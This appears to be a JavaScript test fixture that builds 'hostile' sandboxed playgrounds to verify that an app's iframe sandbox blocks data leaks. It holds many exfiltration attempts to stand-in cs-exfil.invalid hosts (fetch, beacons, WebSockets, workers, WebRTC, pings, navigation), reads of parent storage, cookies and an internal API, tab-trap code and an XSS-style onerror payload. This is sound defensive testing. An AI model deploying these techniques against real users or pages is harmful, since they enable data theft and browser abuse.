/**
 * Story files for the sandbox checks of scripts/verify-story.mjs (design §10.10 and §17.5).
 *
 * - gateStoryExport: one chapter with (a) an honest playground whose script writes text and makes
 *   the frame report its size, and (b) a playground that navigates to https://example.invalid/;
 *   a second chapter with (c) a later inline script that doesn't parse (a raw line break in a
 *   string, the real-agent finding H3) and (d) a script error whose message carries markup.
 * - hostileStoryExport: 8 ready chapters, ≤ 2 playgrounds each, covering the 16 hostile items.
 *   Every attempt runs in its own try, aims at a unique host `<case>.cs-exfil.invalid` and writes
 *   "blocked" or "NOT BLOCKED: …" into the frame's #r element. The request log of the page is the
 *   authority; the frame's own text is a hint (some channels can't be observed from inside).
 *
 * Both are valid `codesplainer/story` files within the normal limits, imported through
 * POST /api/import like any shared story.
 */

export const EXFIL_DOMAIN = 'cs-exfil.invalid';
export const GATE_HOST = 'example.invalid';

const host = (item) => `i${item}.${EXFIL_DOMAIN}`;
const url = (item, path = '') => `https://${host(item)}/${path}?m=marker-${item}`;

/** Result list + helpers every hostile playground starts with. */
const PRELUDE = [
  '<style>body{padding:8px;font:12px/1.4 var(--cs-mono,monospace);color:var(--cs-fg)}',
  'pre{margin:0;white-space:pre-wrap}</style>',
  '<pre id="r"></pre>',
  '<script>',
  'var R=document.getElementById("r");',
  'function rep(n,v){R.textContent+=n+": "+v+"\\n";}',
  'function done(ms){setTimeout(function(){R.setAttribute("data-done","1");},ms||0);}',
  '</script>',
].join('');

const script = (body) => `<script>${body}</script>`;

/** The playgrounds, one per hostile item (1-16). */
const ITEMS = {
  1: {
    title: 'Item 1: fetch and XHR',
    html: script(`
try{fetch("${url(1, 'fetch')}").then(function(){rep("fetch","NOT BLOCKED: resolved");},function(){rep("fetch","blocked");});}catch(e){rep("fetch","blocked");}
try{var x=new XMLHttpRequest();x.open("GET","${url(1, 'xhr')}");x.onload=function(){rep("xhr","NOT BLOCKED");};x.onerror=function(){rep("xhr","blocked");};x.send();}catch(e){rep("xhr","blocked");}
try{var y=new XMLHttpRequest();y.open("GET","${url(1, 'sync')}",false);y.send();rep("sync xhr","NOT BLOCKED: "+y.status);}catch(e){rep("sync xhr","blocked");}
done(1500);`),
  },
  2: {
    title: 'Item 2: image, CSS and font',
    html:
      `<style>.bg{width:8px;height:8px;background:url(${url(2, 'bg.png')})}` +
      `@font-face{font-family:Exfil;src:url(${url(2, 'f.woff')})}.f{font-family:Exfil}</style>` +
      '<div class="bg"></div><span class="f">font</span>' +
      script(`
try{var im=new Image();im.onload=function(){rep("image","NOT BLOCKED");};im.onerror=function(){rep("image","blocked");};im.src="${url(2, 'img.png')}";}catch(e){rep("image","blocked");}
rep("css background","see the request log");
try{document.fonts.load("12px Exfil").then(function(f){rep("font",f.length?"NOT BLOCKED":"blocked");},function(){rep("font","blocked");});}catch(e){rep("font","blocked");}
done(1500);`),
  },
  3: {
    title: 'Item 3: sendBeacon',
    html: script(`
try{var ok=navigator.sendBeacon("${url(3, 'beacon')}","marker-3");rep("sendBeacon",ok?"queued (see the request log)":"blocked");}catch(e){rep("sendBeacon","blocked");}
done(800);`),
  },
  4: {
    title: 'Item 4: WebSocket and EventSource',
    html: script(`
try{var w=new WebSocket("wss://${host(4)}/ws");w.onopen=function(){rep("websocket","NOT BLOCKED");};w.onerror=function(){rep("websocket","blocked");};}catch(e){rep("websocket","blocked");}
try{var s=new EventSource("${url(4, 'es')}");s.onopen=function(){rep("eventsource","NOT BLOCKED");};s.onerror=function(){rep("eventsource","blocked");s.close();};}catch(e){rep("eventsource","blocked");}
done(1500);`),
  },
  5: {
    title: 'Item 5: dynamic import and workers',
    html: script(`
try{import("${url(5, 'x.js')}").then(function(){rep("import()","NOT BLOCKED");},function(){rep("import()","blocked");});}catch(e){rep("import()","blocked");}
try{var w1=new Worker("data:text/javascript,fetch('${url(5, 'w1')}')");w1.onerror=function(){rep("data: worker","blocked");};}catch(e){rep("data: worker","blocked");}
try{var b=new Blob(["fetch('${url(5, 'w2')}')"],{type:"text/javascript"});var w2=new Worker(URL.createObjectURL(b));w2.onerror=function(){rep("blob: worker","blocked");};}catch(e){rep("blob: worker","blocked");}
done(1500);`),
  },
  6: {
    title: 'Item 6: navigation, popups, forms',
    html:
      `<form id="f" action="${url(6, 'form')}" method="get"><input name="m" value="marker-6"></form>` +
      `<a id="a" target="_top" href="${url(6, 'top-link')}">top</a>` +
      script(`
try{top.location="${url(6, 'top')}";rep("top.location","no throw (see the page URL)");}catch(e){rep("top.location","blocked");}
try{var p=window.open("${url(6, 'popup')}");rep("window.open",p?"NOT BLOCKED":"blocked");}catch(e){rep("window.open","blocked");}
try{document.getElementById("f").submit();rep("form submit","no throw (see the request log)");}catch(e){rep("form submit","blocked");}
try{document.getElementById("a").click();rep("target=_top link","clicked (see the page URL)");}catch(e){rep("target=_top link","blocked");}
done(0);
setTimeout(function(){location="${url(6, 'self')}";},400);`),
  },
  7: {
    title: 'Item 7: parent, storage, cookies, app API',
    html: script(`
try{var d=parent.document;rep("parent.document","NOT BLOCKED: "+typeof d);}catch(e){rep("parent.document","blocked");}
try{localStorage.setItem("own","1");var keys=[];for(var i=0;i<localStorage.length;i++)keys.push(localStorage.key(i));rep("localStorage",keys.some(function(k){return k.indexOf("codesplainer.")===0;})?"NOT BLOCKED: app keys visible":"blocked (stand-in with "+keys.length+" own key)");}catch(e){rep("localStorage","blocked ("+e.name+")");}
try{rep("document.cookie",document.cookie===""?"blocked (empty)":"NOT BLOCKED: "+document.cookie);}catch(e){rep("document.cookie","blocked");}
try{fetch("/api/workspaces").then(function(r){rep("fetch /api/workspaces","NOT BLOCKED: "+r.status);},function(){rep("fetch /api/workspaces","blocked");});}catch(e){rep("fetch /api/workspaces","blocked");}
var n=document.createElement("iframe");n.srcdoc="<p>nested</p>";n.onload=function(){try{n.contentWindow.localStorage.length;rep("nested localStorage","NOT BLOCKED");}catch(e){rep("nested localStorage","blocked ("+e.name+")");}done(300);};document.body.appendChild(n);`),
  },
  8: {
    title: 'Item 8: script-inserted meta refresh',
    html: script(`
rep("meta refresh","inserted");done(0);
var m=document.createElement("meta");m.httpEquiv="refresh";m.content="0;url=${url(8, 'refresh')}";document.head.appendChild(m);`),
  },
  9: {
    title: 'Item 9: WebRTC from a nested frame (T5 residual)',
    html: script(`
try{var f=document.createElement("iframe");document.body.appendChild(f);var PC=f.contentWindow.RTCPeerConnection;
if(!PC){rep("nested RTCPeerConnection","not available");done(0);}else{
var pc=new PC({iceServers:[{urls:"stun:marker-9.${host(9)}:3478"}]});pc.createDataChannel("x");
pc.createOffer().then(function(o){return pc.setLocalDescription(o);}).then(function(){rep("nested RTCPeerConnection","NOT BLOCKED: offer created (expected residual)");done(500);},function(e){rep("nested RTCPeerConnection","blocked ("+e.name+")");done(0);});}}catch(e){rep("nested RTCPeerConnection","blocked ("+e.name+")");done(0);}`),
  },
  10: {
    title: 'Item 10: script-inserted preconnect and dns-prefetch (T5 residual)',
    html: script(`
try{var a=document.createElement("link");a.rel="preconnect";a.href="https://pre.${host(10)}/";document.head.appendChild(a);rep("preconnect","inserted (DNS not observable here)");}catch(e){rep("preconnect","blocked");}
try{var b=document.createElement("link");b.rel="dns-prefetch";b.href="https://dns.${host(10)}/";document.head.appendChild(b);rep("dns-prefetch","inserted (DNS not observable here)");}catch(e){rep("dns-prefetch","blocked");}
done(500);`),
  },
  11: {
    title: 'Item 11: navigation from a nested frame',
    html: script(`
try{var f=document.createElement("iframe");document.body.appendChild(f);f.contentWindow.location="${url(11, 'nested')}";rep("nested navigation","started (see the request log)");}catch(e){rep("nested navigation","blocked");}
done(1000);`),
  },
  12: {
    title: 'Item 12: nuisances (report only)',
    html:
      '<p><a id="honest" href="#x">Jump to x</a> <button type="button" id="hostile">History spam</button> ' +
      '<button type="button" id="trap">Tab trap</button> <button type="button" id="copy">Copy</button> ' +
      '<input id="field" aria-label="Field"></p><p id="x">x</p>' +
      script(`
document.getElementById("hostile").onclick=function(){
for(var i=0;i<10;i++){location.hash="h"+i;}
for(var j=0;j<10;j++){try{history.pushState(null,"","#p"+j);}catch(e){}}
var f=document.createElement("iframe");f.srcdoc="<p>n</p>";f.onload=function(){try{for(var k=0;k<3;k++)f.contentWindow.history.pushState(null,"","#n"+k);}catch(e){}rep("history spam","done");};document.body.appendChild(f);};
document.getElementById("trap").onclick=function(){
var t=document.getElementById("field");t.addEventListener("blur",function(){setTimeout(function(){t.focus();},0);});
var f=document.createElement("iframe");f.srcdoc="<input id=i><script>document.getElementById('i').focus();document.addEventListener('keydown',function(e){e.preventDefault();},true)<\\/script>";document.body.appendChild(f);rep("tab trap","armed");};
document.getElementById("copy").onclick=function(){try{var ta=document.createElement("textarea");ta.value="marker-12-clipboard";document.body.appendChild(ta);ta.select();var ok=document.execCommand("copy");rep("execCommand copy",ok?"returned true":"returned false");}catch(e){rep("execCommand copy","blocked");}};
rep("nuisances","ready");done(0);`),
  },
  13: {
    title: 'Item 13: speculation rules',
    html:
      '<script type="speculationrules">' +
      JSON.stringify({
        prefetch: [{ source: 'list', urls: [url(13, 'prefetch')] }],
        prerender: [{ source: 'list', urls: [url(13, 'prerender')] }],
      }) +
      '</script>' +
      script('rep("speculation rules","inserted (see the request log)");done(1500);'),
  },
  14: {
    title: 'Item 14: hyperlink ping',
    html:
      `<a id="p" ping="${url(14, 'ping')}" href="#p">ping</a>` +
      script(
        'try{document.getElementById("p").click();rep("a ping","clicked (see the request log)");}catch(e){rep("a ping","blocked");}done(1000);',
      ),
  },
  15: {
    title: 'Item 15: fetchLater',
    html: script(`
if(typeof window.fetchLater!=="function"){rep("fetchLater","not available");}
else{try{window.fetchLater("${url(15, 'later')}",{activateAfter:0});rep("fetchLater","call accepted (see the request log)");}catch(e){rep("fetchLater","blocked ("+e.name+")");}}
done(800);`),
  },
  16: {
    title: 'Item 16: honest playground compatibility',
    /** A full document: carried <html lang>/<body class onload>, storage and dialog stand-ins. */
    full: true,
    html: [
      '<!doctype html><html lang="en"><head><style>body{padding:8px;color:var(--cs-fg)}</style></head>',
      '<body class="cs-test" onload="init()">',
      '<pre id="r"></pre><input type="range" id="range" aria-label="Range" min="0" max="10" value="3">',
      '<script>',
      'var R=document.getElementById("r");',
      'function init(){var ok=true;var why=[];',
      'try{localStorage.setItem("a","1");if(localStorage.getItem("a")!=="1"){ok=false;why.push("localStorage");}}catch(e){ok=false;why.push("localStorage "+e.name);}',
      'try{sessionStorage.setItem("b","2");if(sessionStorage.getItem("b")!=="2"){ok=false;why.push("sessionStorage");}}catch(e){ok=false;why.push("sessionStorage "+e.name);}',
      'try{document.cookie="c=3";}catch(e){ok=false;why.push("cookie "+e.name);}',
      'try{alert("x");confirm("y");}catch(e){ok=false;why.push("dialogs "+e.name);}',
      'if(!document.body.classList.contains("cs-test")){ok=false;why.push("body class");}',
      'R.textContent=ok?"compat ok":"compat failed: "+why.join(", ");R.setAttribute("data-done","1");}',
      '</script></body></html>',
    ].join(''),
  },
};

/** Chapters of the hostile story: item numbers per chapter (≤ 2 playgrounds each). */
export const HOSTILE_CHAPTERS = [
  [1, 2],
  [3, 4],
  [5, 6],
  [7, 8],
  [9, 10],
  [12, 13],
  [11, 14],
  [15, 16],
];

/** Items whose leaks are the documented T5 residual (report only). */
export const RESIDUAL_ITEMS = [9, 10];
/** Items that navigate their own frame (end in the notice, or stay on their document). */
export const NAVIGATING_ITEMS = [6, 8];

const AT = '2026-01-01T10:00:00.000Z';
const run = (id, purpose) => ({
  id,
  purpose,
  status: 'done',
  attempt: 1,
  provider: 'mock',
  detail: 'balanced',
  warnings: [],
  createdAt: AT,
  completedAt: AT,
  activity: [],
});

function chapter(id, title, blocks) {
  return {
    id,
    title,
    goal: 'Check the sandbox',
    why: 'Runtime verification of story mode',
    kind: 'regular',
    run: run(`run-${id}`, 'story-chapter'),
    version: 1,
    content: { keyPoints: [], blocks, suggestQuiz: false },
    explains: [],
    calibrated: false,
    followUps: [],
    catchUps: [],
    quizzes: [],
  };
}

function storyFile(workspace, id, title, chapters) {
  return {
    format: 'codesplainer/story',
    version: 1,
    exportedAt: AT,
    app: { name: 'Codesplainer', version: 'verify-story' },
    workspace,
    story: {
      id,
      kind: 'code',
      workspaceId: 'exported-workspace',
      title,
      titleEdited: false,
      question: title,
      createdAt: AT,
      updatedAt: AT,
      revision: 1,
      provider: 'mock',
      detail: 'balanced',
      phase: 'reading',
      calibration: { rounds: [], skipped: true },
      outline: { run: run(`run-outline-${id}`, 'story-outline'), title },
      chapters,
      assumptions: [],
      currentChapterId: chapters[0].id,
    },
  };
}

const prose = (id, markdown) => ({ type: 'prose', id, markdown });
const playground = (id, title, html, height = 160) => ({
  type: 'playground',
  id,
  title,
  html,
  height,
});

export const GATE_BROKEN = 'Gate (c): a script that does not parse';
export const GATE_MARKUP = 'Gate (d): an error message with markup';
/** The markup of (d)'s error message: shown as text by the app, never as elements. */
export const MARKUP_MESSAGE = '<img src=x onerror=parent.__csPwned=1><b id="cs-markup">bold</b>';
/** The sandbox gate (§10.10): (a) srcdoc renders and runs script, (b) navigation is stopped. */
export function gateStoryExport(exportedWorkspace) {
  const brokenScript =
    '<button id="go">Go</button><p id="out">idle</p>' +
    "<script>var s = 'status: ok\nattempt: 1';</script>" +
    "<script>document.getElementById('out').textContent = 'line one\nline two';</script>";
  const markupError = `<p>Throws.</p><script>throw new Error(${JSON.stringify(MARKUP_MESSAGE)});</script>`;
  const honest =
    '<p id="gate-text">Gate frame rendered.</p>' +
    '<script>document.getElementById("gate-text").textContent="Gate script ran.";' +
    'document.body.appendChild(document.createElement("div")).style.height="140px";</script>';
  const navigating =
    '<p id="nav-text">About to navigate.</p>' +
    `<script>setTimeout(function(){location="https://${GATE_HOST}/";},300);</script>`;
  return storyFile(exportedWorkspace, 'gate-story', 'Sandbox gate', [
    chapter('gate', 'Sandbox gate', [
      prose('b1', 'Two frames: one honest, one that navigates.'),
      playground('b2', 'Gate (a): srcdoc runs script', honest, 100),
      playground('b3', 'Gate (b): frame navigates', navigating, 100),
    ]),
    chapter('gate-errors', 'Script errors', [
      prose('b1', 'Two frames whose scripts fail: the app shows a notice below each.'),
      playground('b2', GATE_BROKEN, brokenScript, 100),
      playground('b3', GATE_MARKUP, markupError, 100),
    ]),
  ]);
}

/** The hostile fixture of §17.5 (items 1-16 in 8 chapters). */
export function hostileStoryExport(exportedWorkspace) {
  const chapters = HOSTILE_CHAPTERS.map((items, i) =>
    chapter(`hostile-${i + 1}`, `Hostile chapter ${i + 1}`, [
      prose('b1', `Hostile playgrounds: items ${items.join(' and ')}.`),
      ...items.map((item, k) => {
        const it = ITEMS[item];
        return playground(`b${k + 2}`, it.title, it.full ? it.html : PRELUDE + it.html, 220);
      }),
    ]),
  );
  return storyFile(exportedWorkspace, 'hostile-story', 'Hostile playgrounds', chapters);
}

/** Title of the playground of an item (frame title in the page). */
export const itemTitle = (item) => ITEMS[item].title;
